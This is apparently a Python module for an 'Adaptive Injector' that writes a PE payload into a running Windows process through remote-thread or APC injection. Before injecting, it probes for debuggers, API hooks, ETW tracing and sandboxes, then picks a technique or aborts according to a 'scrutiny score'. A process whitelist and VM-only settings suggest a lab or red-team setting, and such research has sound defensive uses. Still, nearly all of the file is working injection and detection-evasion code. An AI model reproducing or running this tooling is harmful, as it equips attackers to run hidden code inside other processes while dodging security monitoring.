import os
import sys
import time
import json
import logging
from pathlib import Path
from typing import Optional, Dict, Any, List
from dataclasses import dataclass, asdict

from .probe import EnvironmentProbe, ProbeResults
from .decision import DecisionEngine, InjectionTechnique
from .safety import SafetyWrapper, SafetyError
from . import utils

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)


@dataclass
class InjectionResult:
    success: bool
    technique_used: str
    scrutiny_score: int
    probe_details: Dict[str, Any]
    error_message: Optional[str]
    execution_time_ms: int
    sample_id: Optional[str] = None
    pe_file: Optional[str] = None
    timestamp: Optional[str] = None
    injection_success: Optional[bool] = None
    defender_caught: Optional[bool] = None
    technique_fallback: Optional[bool] = None


class InjectionEngine:
    def __init__(self, technique: str, config: Optional[Dict[str, Any]] = None):
        self.technique_name = technique
        self.config = config or {}
        self.probe_config = self.config.get('detection', {})
        self.decision_config = self.config.get('decision', {})
        
        self.technique = InjectionTechnique(technique) if technique != "Abort" else InjectionTechnique.ABORT
        self.probe = EnvironmentProbe(self.probe_config)
        self.decision = DecisionEngine(self.decision_config)
        
    def _load_payload(self, pe_file_path: str) -> Optional[bytes]:
        try:
            with open(pe_file_path, 'rb') as f:
                return f.read()
        except Exception as e:
            logger.error(f"Failed to load payload: {e}")
            return None
    
    def _inject_standard(self, target_pid: int, payload: bytes) -> bool:
        if utils.is_windows():
            try:
                with utils.ProcessHandle(target_pid) as ph:
                    if not ph.is_valid():
                        logger.error("Failed to open process handle")
                        return False
                    
                    payload_addr = ph.alloc(len(payload))
                    if not payload_addr:
                        logger.error("Failed to allocate memory")
                        return False
                    
                    if not ph.write(payload_addr, payload):
                        logger.error("Failed to write payload to process")
                        return False
                    
                    thread_handle = ph.create_thread(payload_addr)
                    if not thread_handle:
                        logger.error("Failed to create remote thread")
                        return False
                    
                    utils.close_handle(thread_handle)
                    logger.info("Standard injection successful")
                    return True
            except Exception as e:
                logger.error(f"Standard injection error: {e}")
                return False
        return False
    
    def _inject_apc(self, target_pid: int, payload: bytes) -> bool:
        if utils.is_windows():
            try:
                threads = utils.enumerate_threads(target_pid)
                if not threads:
                    logger.error("No threads found in target process")
                    return False
                
                for target_tid in threads:
                    thread_handle = utils.open_thread(target_tid)
                    if not thread_handle:
                        continue
                    
                    try:
                        with utils.ProcessHandle(target_pid) as ph:
                            if not ph.is_valid():
                                utils.close_handle(thread_handle)
                                continue
                            
                            payload_addr = ph.alloc(len(payload))
                            if not payload_addr:
                                utils.close_handle(thread_handle)
                                continue
                            
                            if not ph.write(payload_addr, payload):
                                utils.close_handle(thread_handle)
                                continue
                            
                            if utils.queue_user_apc(thread_handle, payload_addr):
                                logger.info(f"APC injection queued successfully to thread {target_tid}")
                                utils.close_handle(thread_handle)
                                return True
                            else:
                                utils.close_handle(thread_handle)
                                continue
                    except Exception as e:
                        logger.error(f"APC injection error on thread {target_tid}: {e}")
                        utils.close_handle(thread_handle)
                        continue
                        
                logger.error("APC injection failed on all threads")
                return False
            except Exception as e:
                logger.error(f"APC injection error: {e}")
                return False
        return False
    
    def _inject_with_dll(self, target_pid: int, pe_file_path: str) -> bool:
        if self.technique == InjectionTechnique.STANDARD:
            return utils.inject_via_std_dll(target_pid, pe_file_path)
        elif self.technique == InjectionTechnique.APC:
            return utils.inject_via_apc_dll(target_pid, pe_file_path)
        return False
    
    def inject(self, target_pid: int, pe_file_path: str) -> bool:
        if self.technique == InjectionTechnique.ABORT:
            logger.info("Injection aborted due to high scrutiny score")
            return False
        
        if utils.is_windows():
            if utils.load_injection_dll(self.technique_name):
                return self._inject_with_dll(target_pid, pe_file_path)
            
            payload = self._load_payload(pe_file_path)
            if not payload:
                return False
            
            if self.technique == InjectionTechnique.STANDARD:
                return self._inject_standard(target_pid, payload)
            elif self.technique == InjectionTechnique.APC:
                return self._inject_apc(target_pid, payload)
        
        return False
    
    def cleanup(self) -> None:
        pass


def run_injection(
    pe_file_path: str,
    target_process: str = "notepad.exe",
    timeout_seconds: int = 30,
    force_technique: Optional[str] = None,
    config: Optional[Dict[str, Any]] = None
) -> InjectionResult:
    start_time = time.time()
    
    cfg = config.copy() if config else {}
    cfg.setdefault('safety', {})
    cfg.setdefault('detection', {})
    cfg.setdefault('decision', {})
    
    safety_config = cfg['safety']
    detection_config = cfg['detection']
    decision_config = cfg['decision']
    
    probe = EnvironmentProbe(detection_config)
    decision = DecisionEngine(decision_config)
    safety = SafetyWrapper(safety_config)
    
    if not os.path.exists(pe_file_path):
        return InjectionResult(
            success=False,
            technique_used="None",
            scrutiny_score=0,
            probe_details={},
            error_message=f"PE file not found: {pe_file_path}",
            execution_time_ms=int((time.time() - start_time) * 1000)
        )
    
    if not safety.validate_target_process(target_process):
        return InjectionResult(
            success=False,
            technique_used="None",
            scrutiny_score=0,
            probe_details={},
            error_message=f"Process {target_process} not in whitelist",
            execution_time_ms=int((time.time() - start_time) * 1000)
        )
    
    target_pid = utils.find_process_pid(target_process)
    if not target_pid:
        target_pid = utils.spawn_process(target_process)
        time.sleep(0.5)
        
    if not target_pid:
        return InjectionResult(
            success=False,
            technique_used="None",
            scrutiny_score=0,
            probe_details={},
            error_message=f"Could not find or spawn {target_process}",
            execution_time_ms=int((time.time() - start_time) * 1000)
        )
    
    probe_results = probe.full_probe(target_pid)
    scrutiny_score = probe.get_scrutiny_score(target_pid)
    
    selected_technique = decision.select_technique(scrutiny_score, force_technique)
    technique_name = selected_technique.value
    
    injection_success = False
    error_message = None
    technique_fallback = False
    
    if selected_technique != InjectionTechnique.ABORT:
        engine = InjectionEngine(technique_name, config)
        
        try:
            injection_success = engine.inject(target_pid, pe_file_path)
        except Exception as e:
            error_message = str(e)
            logger.error(f"Injection failed: {e}")
        
        if not injection_success and technique_name == "APC":
            engine_std = InjectionEngine("Standard", config)
            try:
                injection_success = engine_std.inject(target_pid, pe_file_path)
                if injection_success:
                    technique_fallback = True
                    technique_name = "Standard"
            except Exception:
                pass
    else:
        error_message = "Injection aborted: scrutiny score too high"
    
    execution_time_ms = int((time.time() - start_time) * 1000)
    
    return InjectionResult(
        success=selected_technique != InjectionTechnique.ABORT and injection_success,
        technique_used=technique_name,
        scrutiny_score=scrutiny_score,
        probe_details=asdict(probe_results),
        error_message=error_message,
        execution_time_ms=execution_time_ms,
        sample_id=Path(pe_file_path).stem,
        pe_file=pe_file_path,
        timestamp=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        injection_success=injection_success,
        defender_caught=False,
        technique_fallback=technique_fallback
    )


def create_default_config() -> Dict[str, Any]:
    return {
        "safety": {
            "allowed_processes": ["notepad.exe"],
            "vm_only": True,
            "auto_terminate_seconds": 30,
            "verify_hypervisor_bit": True
        },
        "detection": {
            "critical_apis": [
                "CreateRemoteThread", "VirtualAllocEx", "WriteProcessMemory",
                "QueueUserAPC", "ResumeThread", "NtQueueApcWorkItem", "RtlCreateUserThread"
            ],
            "hook_bytes": [0xE9, 0x68, 0xCC],
            "timing_rdtsc_threshold_ms": 100,
            "etw_query_timeout_ms": 5000
        },
        "decision": {
            "standard_max_score": 2,
            "apc_max_score": 5,
            "abort_min_score": 6
        }
    }


def load_config(config_path: str) -> Dict[str, Any]:
    try:
        import yaml
        with open(config_path, 'r') as f:
            return yaml.safe_load(f)
    except Exception as e:
        logger.warning(f"Failed to load config from {config_path}: {e}, using defaults")
        return create_default_config()


def main():
    import argparse
    
    parser = argparse.ArgumentParser(description="Adaptive Injector")
    parser.add_argument("--pe", required=True, help="Path to PE file to inject")
    parser.add_argument("--target", default="notepad.exe", help="Target process name")
    parser.add_argument("--timeout", type=int, default=30, help="Timeout in seconds")
    parser.add_argument("--force-technique", choices=["Standard", "APC", "Abort"], 
                       help="Force specific technique")
    parser.add_argument("--config", help="Path to config.yaml")
    parser.add_argument("--dry-run", action="store_true", help="Probe only, no injection")
    parser.add_argument("--output", help="Output JSON file for result")
    
    args = parser.parse_args()
    
    config = create_default_config()
    if args.config and os.path.exists(args.config):
        config = load_config(args.config)
    
    if args.dry_run:
        probe = EnvironmentProbe(config.get('detection', {}))
        target_pid = utils.find_process_pid(args.target)
        if target_pid:
            probe_dict = probe.get_probe_dict(target_pid)
            print(json.dumps(probe_dict, indent=2))
        else:
            print(json.dumps({"error": f"Could not find process {args.target}"}))
        return
    
    result = run_injection(
        args.pe,
        args.target,
        args.timeout,
        args.force_technique,
        config
    )
    
    result_dict = asdict(result)
    
    print("=== Injection Result ===")
    print(f"PE File: {result.pe_file}")
    print(f"Success: {result.success}")
    print(f"Technique: {result.technique_used}")
    print(f"Scrutiny Score: {result.scrutiny_score}")
    print("Probes:")
    print(f"  - Debugger: {result.probe_details.get('debugger_detected', False)}")
    print(f"  - Hooks: {result.probe_details.get('hooks_detected', [])}")
    print(f"  - ETW: {result.probe_details.get('etw_detected', False)}")
    print(f"  - Sandbox: {result.probe_details.get('sandbox_detected', False)}")
    print(f"Execution Time: {result.execution_time_ms}ms")
    if result.error_message:
        print(f"Error: {result.error_message}")
    
    if args.output:
        with open(args.output, 'w') as f:
            json.dump(result_dict, f, indent=2)


if __name__ == "__main__":
    main()
